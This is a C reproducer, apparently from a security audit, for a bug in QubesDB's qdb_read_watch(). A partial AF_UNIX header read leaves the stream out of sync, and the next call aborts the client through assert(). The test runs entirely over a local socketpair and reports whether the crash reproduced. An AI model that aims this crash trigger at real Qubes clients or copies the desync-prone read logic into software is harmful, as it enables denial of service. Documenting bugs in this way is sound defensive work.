#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <signal.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/socket.h>
#include <sys/wait.h>
#include <unistd.h>

#include "<lanes>/qubeswave/trees/r44/qubes-core-qubesdb/client/qdb-client.c"

int main(void) {
    printf("=== Q44-G-0053-01: Partial AF_UNIX read in qdb_read_watch() desyncs stream and aborts via assert() ===\n");
    printf("[STRUCT] sizeof(struct qdb_hdr) = %zu\n", sizeof(struct qdb_hdr));

    int sv[2];
    if (socketpair(AF_UNIX, SOCK_STREAM, 0, sv) != 0) {
        perror("socketpair");
        return 1;
    }
    int flags = fcntl(sv[1], F_GETFL, 0);
    fcntl(sv[1], F_SETFL, flags | O_NONBLOCK);

    const int n_hdrs = 5000;
    size_t total_bytes = (size_t)n_hdrs * sizeof(struct qdb_hdr);
    struct qdb_hdr *batch = calloc((size_t)n_hdrs, sizeof(struct qdb_hdr));
    for (int i = 0; i < n_hdrs; i++) {
        batch[i].type = QDB_RESP_WATCH;
        snprintf(batch[i].path, sizeof(batch[i].path), "/audio-input-request/vm%d", i % 10);
        batch[i].data_len = 0;
    }

    ssize_t n_written = write(sv[1], batch, total_bytes);
    if (n_written <= 0) {
        perror("nonblock write");
        return 1;
    }
    int complete_hdrs = (int)(n_written / (ssize_t)sizeof(struct qdb_hdr));
    int rem = (int)(n_written % (ssize_t)sizeof(struct qdb_hdr));
    printf("[KERNEL AF_UNIX NONBLOCK WRITE] attempted=%zu wrote=%zd complete_hdrs=%d partial_remainder_mod_72=%d\n",
           total_bytes, n_written, complete_hdrs, rem);

    if (rem == 0) {
        printf("NOTE: first write happened to align mod 72; draining 1 hdr and writing again\n");
        struct qdb_hdr tmp;
        (void)read(sv[0], &tmp, sizeof(tmp));
        ssize_t n2 = write(sv[1], batch, total_bytes);
        if (n2 > 0) {
            n_written += n2 - (ssize_t)sizeof(tmp);
            complete_hdrs = (int)(n_written / (ssize_t)sizeof(struct qdb_hdr));
            rem = (int)(n_written % (ssize_t)sizeof(struct qdb_hdr));
            printf("[RETRY] wrote=%zd total_queued=%zd complete_hdrs=%d rem=%d\n", n2, n_written, complete_hdrs, rem);
        }
    }

    struct qdb_handle h;
    memset(&h, 0, sizeof(h));
    h.fd = sv[0];
    h.connected = 1;

    int drained = 0;
    for (int i = 0; i < complete_hdrs; i++) {
        char *p = qdb_read_watch(&h);
        if (!p) {
            printf("UNEXPECTED NULL while draining complete watch %d\n", i);
            return 1;
        }
        free(p);
        drained++;
    }
    printf("[DRAINED] %d complete watch headers read cleanly\n", drained);

    errno = 0;
    char *partial_ret = qdb_read_watch(&h);
    int saved_errno = errno;
    printf("[PARTIAL READ] qdb_read_watch() on trailing %d bytes returned %s, errno=%d (EPIPE=%d), h.connected=%d, h.fd=%d\n",
           rem, partial_ret ? partial_ret : "NULL", saved_errno, EPIPE, h.connected, h.fd);

    int tail_len = (int)sizeof(struct qdb_hdr) - rem;
    const char *raw_batch = (const char *)batch;
    ssize_t n_tail = write(sv[1], raw_batch + n_written, (size_t)tail_len + sizeof(struct qdb_hdr));
    printf("[FLUSH TAIL] wrote %zd bytes (remaining %d tail bytes + next 72B header)\n", n_tail, tail_len);

    fflush(stdout);
    pid_t pid = fork();
    int sigabrt_hit = 0;
    if (pid == 0) {
        char *p = qdb_read_watch(&h);
        printf("UNEXPECTED: child did not abort, got %s\n", p ? p : "NULL");
        _exit(0);
    } else if (pid > 0) {
        int status = 0;
        waitpid(pid, &status, 0);
        int sig = WIFSIGNALED(status) ? WTERMSIG(status) : 0;
        sigabrt_hit = (sig == SIGABRT);
        printf("[DESYNC NEXT CALL] child_signaled=%d signal=%d (SIGABRT=%d)\n",
               WIFSIGNALED(status), sig, SIGABRT);
    }

    close(sv[0]);
    close(sv[1]);
    free(batch);

    int ok = (rem > 0 && partial_ret == NULL && saved_errno != EPIPE && h.connected == 1 && sigabrt_hit == 1);
    printf("RESULT: %s\n", ok ? "REPRODUCED" : "FAILED");
    return ok ? 0 : 1;
}
